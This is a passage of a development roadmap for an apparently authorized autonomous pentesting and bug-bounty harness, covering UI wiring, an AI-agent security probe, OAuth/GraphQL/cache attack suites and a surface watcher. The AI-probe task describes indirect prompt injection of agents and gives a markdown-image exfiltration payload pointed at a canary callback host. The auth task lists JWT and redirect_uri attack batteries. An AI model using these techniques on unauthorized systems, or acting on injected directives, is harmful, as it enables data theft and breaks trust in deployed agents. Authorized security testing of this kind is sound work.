  3. Policy violations (production hit on staging-only program; noisy scanner on `no_noisy_scanners` program) **block the action** with a UI warning event, never a silent drop.
- **Verification & Acceptance Criteria:**
  - Property test: aggregate RPS across 4 concurrent lanes + 2 CLI sub-harness fixtures never exceeds the configured limit; required headers present on 100% of emitted requests; 429-stub server triggers automatic rate reduction.
- **Research References:**
  - **Token bucket** algorithm: <https://en.wikipedia.org/wiki/Token_bucket>
  - `aiolimiter` (async token-bucket implementation to mirror/vendor): <https://github.com/mjpieters/aiolimiter>
  - **RFC 6585** (429 Too Many Requests + `Retry-After`): <https://datatracker.ietf.org/doc/html/rfc6585>
  - mitmproxy addon API (shared bucket at egress): <https://docs.mitmproxy.org/stable/>

### `TASK-29` — Live UI Wiring (DAG Lanes, Active Chains, Blueprint Status, Verification Gate) + Phase 5 Exit Gate
- **Phase:** Phase 5
- **Depends On:** `TASK-26`, `TASK-27`, `TASK-28`
- **Goal:** Operator visibility into the swarm, and proof of XBOW/Strix-class orchestration on ground truth.
- **Files to Create / Modify:**
  - `harness/server/app.py` + live UI templates (four new panels)
  - `tests/test_phase5_orchestration_gate.py`
  - `benchmarks/scoreboard.tsv` (append Phase 5 row)
- **Implementation Specifications:**
  1. UI panels (loopback server only): **DAG Lanes** (per-slot worker, model, turn count, current stage), **Active Chains** (chain instance, stage progress, terminal-oracle verdict), **Blueprint status** (triggered/queued/aborted + schema errors), **Verification Gate** (candidate queue with verifier verdicts, CVSS/BQS, one-click report draft).
  2. Exit gate: `harness bench --suite full` over `crAPI`, `Juice Shop`, 15+ XBOW challenges: **≥65% exploit capture, 0% FP** post-verifier; **≥2 multi-step chained exploits** produced automatically by the Chaining Pass (not hand-invoked); rate limiter shows 0 violations; ResourceGuard clean.
  3. Append scoreboard row; update roadmap §6 scorecard from verified numbers only.
- **Verification & Acceptance Criteria:**
  - Gate test green in CI; chained-exploit evidence chains show facts from ≥2 distinct tools; panels render live state in browser smoke test.
- **Research References:**
  - XBOW benchmarks + scoring methodology: <https://github.com/xbow-engineering/validation-benchmarks>
  - XBOW autonomous-pentesting public results (SOTA context): <https://xbow.com/blog> (verify current slugs when citing)

---

## Phase 6 — High-Growth Specialized Modules: AI/Agentic Targets (OWASP ASI) & Deep Auth Protocols

### `TASK-30` — AI / LLM & Agentic Security Assessment Module (`ai_agent_probe.py`, OWASP ASI)
- **Phase:** Phase 6
- **Depends On:** `TASK-18`, `TASK-24`
- **Goal:** Impact-driven assessment of AI surfaces (chat, RAG ingestion, copilot widgets, MCP/tool-calling APIs) — leaks, SSRF/XSS via agent output, cross-tenant memory — **not** harmless jailbreaks.
- **Files to Create / Modify:**
  - `harness/tools/ai_agent_probe.py`
  - `playbooks/blueprints/ai-agentic.yaml` (blueprint format from `TASK-24`)
  - `harness/core/attack_catalog.py` (ASI vector entries), `harness/adapters/registry.py`
  - `tests/test_ai_agent_probe.py`
- **Implementation Specifications:**
  1. Auto-trigger from profiling signatures: chat/completion endpoints (`messages[]` schemas), upload flows feeding ingestion, copilot-widget JS markers, MCP/tool-calling JSON-RPC surfaces; registered as blueprint trigger conditions.
  2. **Indirect prompt injection (ASI01):** canary directives embedded in content the agent later reads (uploaded doc, profile bio, ticket, fetched page) asking only for *benign observable actions* (fetch OAST URL, echo unique nonce); success = canary action executed or cross-context data echoed; no manipulation chains in scope.
  3. **Tool misuse / SSRF-XSS via agent output (ASI02/ASI05):** rendered-Markdown image exfil `![x](https://<oast-canary>/?leak=...)` → OAST callback proves stored-output exfiltration; agent URL-fetch/search tools probed against internal ranges + OAST (SSRF parity with `TASK-18` oracles; IMDS probe per AWS IMDSv2 doc).
  4. **Cross-tenant RAG/memory leakage (ASI03/ASI06):** Account A seeds unique-phrase document; Account B runs retrieval-variant prompts; confirmation only on exact-phrase match → differential proof for `TASK-27` verifier.
  5. MCP pass: enumerate `tools/list`; probe tool endpoints for auth inheritance (does the tool act as caller or as service?) via A/B slots.
  6. Jailbreak-without-impact stays `WeakSignal`; every finding carries a mandatory impact statement (boundary crossed / data leaked / tool invoked).
- **Verification & Acceptance Criteria:**
  - Local RAG fixture (two tenants, shared index): A→B unique-phrase leak detected, secure fixture clean; markdown-image OAST oracle fires against image-rendering test agent; **Phase-6 exit gate part A** green; canaries never mutate fixture state destructively.
- **Research References:**
  - **OWASP GenAI Security Project** — Top-10 for LLM Applications & Agentic Security Initiative (ASI taxonomy): <https://genai.owasp.org/>
  - Greshake et al., **Not What You've Signed Up For: Compromising Real-World LLM-Integrated Applications with Indirect Prompt Injection** (canonical indirect-injection threat model): <https://arxiv.org/abs/2302.12173>
  - Liu et al., **Prompt Injection attack against LLM-integrated Applications**: <https://arxiv.org/abs/2306.05499>
  - Simon Willison — **prompt-injection tag** (2024–2026 running commentary & exploit writeups): <https://simonwillison.net/tags/prompt-injection/>
  - **MITRE ATLAS** (adversarial tactics/techniques for AI systems — technique IDs in writeups): <https://atlas.mitre.org/>
  - **Model Context Protocol** spec (tool enumeration): <https://modelcontextprotocol.io/>
  - **AgentDojo**: A Emulation Environment for Evaluating Prompt Injection Attacks & Defenses in LLM Agents (verified benchmark taxonomy): <https://arxiv.org/abs/2406.13352>
  - **PoisonedRAG**: Knowledge Poisoning Attack against Retrieval-Augmented Generation (RAG poisoning threat model): <https://arxiv.org/abs/2402.07867>

### `TASK-31` — Deep Auth Protocol Module (`auth_protocols.py`: OAuth2/OIDC, GraphQL, Cache Poisoning/Smuggling)
- **Phase:** Phase 6
- **Depends On:** `TASK-14`, `TASK-15`, `TASK-24`
- **Goal:** Specialized suites for the three highest-value protocol classes on modern targets, all detected safely.
- **Files to Create / Modify:**
  - `harness/tools/auth_protocols.py`
  - `playbooks/blueprints/oauth-deep.yaml`, `graphql-deep.yaml`, `cache-edge.yaml`
  - `harness/core/attack_catalog.py`, `tests/test_auth_protocols.py`
- **Implementation Specifications:**
  1. **OAuth2/OIDC:** `redirect_uri` matcher battery (path traversal, subdomain/prefix/suffix matching, `//` tricks, open-redirect chaining) tested with state-bound harmless redirects; missing `state`/PKCE CSRF checks; token leakage via `Referer`; scope escalation probes; JWT algorithm-confusion battery (`alg=none`, RS→HS) via `http_replay` auth slots; all rules per RFC 9700 / OAuth 2.1.
  2. **GraphQL deep suite:** introspection; when disabled, **clairvoyance-style** schema recovery (field-suggestion errors + persisted-query probing); batching/aliasing rate-limit bypass (one request, N aliases → budget accounting check); nested-resolver authorization traversal (IDOR inside nested objects using A/B matrix slots); depth/complexity probe limited to a single escalating query.
  3. **Cache poisoning & deception (safe):** unkeyed-input battery (`X-Forwarded-Host`, `X-Original-URL`, custom headers) with poison→verify→bust self-comparison; Web Cache Deception (`/account/profile.css`-style) verified via isolated second fetch; never warm-poison shared caches with writes.
  4. **Smuggling (detection only):** CL.TE/TE.CL canary probes with unique correlation token proving frame hijack; abort ladder on 5xx storm.
- **Verification & Acceptance Criteria:**
  - **Phase-6 exit gate part B** green: keycloak-style fixture yields verified `redirect_uri` bypass + missing-state finding; GraphQL fixture (auth'd Hasura, introspection off) yields nested-resolver IDOR proven via A/B slots; cache/smuggling suites 0 FP on hardened configs; all probes idempotent-or-rolled-back.
- **Research References:**
  - PortSwigger Academy — **OAuth authentication**: <https://portswigger.net/web-security/oauth>
  - **RFC 9700** (OAuth 2.0 Security BCP): <https://datatracker.ietf.org/doc/html/rfc9700>
  - **RFC 9309** (OAuth 2.1 BCP I-D): <https://datatracker.ietf.org/doc/html/rfc9309>
  - `jwt_tool` (JWT attack matrix reference): <https://github.com/ticarpi/jwt_tool>
  - **Clairvoyance** (GraphQL schema extraction, introspection disabled): <https://github.com/nikitastupin/clairvoyance>
  - PortSwigger Academy — **Web cache poisoning**: <https://portswigger.net/web-security/web-cache-poisoning>
  - PortSwigger research — **Web Cache Deception**: <https://portswigger.net/research/web-cache-deception>
  - PortSwigger Academy — HTTP request smuggling family (framing-delta detection; canonical index): <https://portswigger.net/web-security>

---

## Phase 7 — Continuous Freshness & Change-Detection Watcher (Beating Duplicates)

### `TASK-32` — Continuous Asset & JS-Diff Surface Watcher (`surface_watcher.py`) + UI Delta Alerts + Delta-Triggered Hunts
- **Phase:** Phase 7
- **Depends On:** `TASK-12`, `TASK-22`
- **Goal:** Low-noise scheduled watcher spotting new surface (subdomains, JS chunks, API routes, new programs) hours after deployment, alerting in UI with **one-click precision hunt strictly on the delta**.
- **Files to Create / Modify:**
  - `harness/tools/surface_watcher.py`
  - `harness/core/scheduler.py` (per-program 6–24h cadence)
  - Vault state: `surface_snapshots/BP-XXXX.json`
  - `harness/server/app.py` (UI alert card + one-click hunt), `playbooks/blueprints/delta-hunt.yaml`
  - `tests/test_surface_watcher.py`, `tests/test_delta_hunter.py`
- **Implementation Specifications:**
  1. Passive-first checks per tracked `BP-XXXX.md`: CT-log polling (`crt.sh`; CertSpotter API as second source) + passive subdomain enumeration for new staging/canary/beta/microservice hosts; fetch tracked SPA entrypoints, hash JS bundle URLs + extracted API-route strings, diff vs previous vault snapshot; monitor program directories (Intigriti, YesWeHack, HackerOne, HackCert, Patchstack) for new launches/scope expansions.
  2. All polling runs through the `TASK-28` global bucket at **idle priority** (never starves an active hunt); failures degrade silently with bounded retries; alerts only on state transitions.
  3. Diffs emit structured `SurfaceDelta {new_hosts[], new_js_chunks[], new_routes[], removed[]}` into the graph (`TASK-22`) as `WeakSignal` nodes.
  4. **Delta-triggered precision hunt:** trigger = new in-scope subdomain **or** ≥3 new routes/chunks → UI card ("New surface on `BP-XXXX`: 4 new `/api/v3/billing/*` endpoints") + one-click `delta-hunt` blueprint binding stages strictly to delta nodes (new endpoints → autorize matrix + race screen if state-changing; JS chunks → sourcemap RE `TASK-12`; new hosts → Edge-to-Internal chain); auto-cancel out-of-scope artifacts (wildcard-cert noise, CDN edges) with logged reason; per-program `delta_budget`.
  5. Freshness ledger: detection→hunt→report latency per program logged to `benchmarks/scoreboard.tsv` (proves "hours, not days").
- **Verification & Acceptance Criteria:**
  - Fixture replay: planted new subdomain + 4 new routes → exact delta; unchanged site → empty delta; CT-API outage → no alert spam; simulated vulnerable-deploy delta flagged by one-click hunt within idle budget; out-of-scope delta auto-cancelled with reason.
- **Research References:**
  - **crt.sh** CT search (passive subdomain discovery): <https://crt.sh/>
  - **CertSpotter API** (CT monitoring w/ tag filters): <https://sslmate.com/certspotter/api/>
  - ProjectDiscovery **subfinder** (passive enumeration architecture reference): <https://github.com/projectdiscovery/subfinder>
  - **HackCert** program directory (Polish programs, e.g. Allegro-class scopes): <https://hack.cert.pl/>
  - OWASP WSTG — reconnaissance/change-testing discipline: <https://owasp.org/www-project-web-security-testing-guide/v42/>
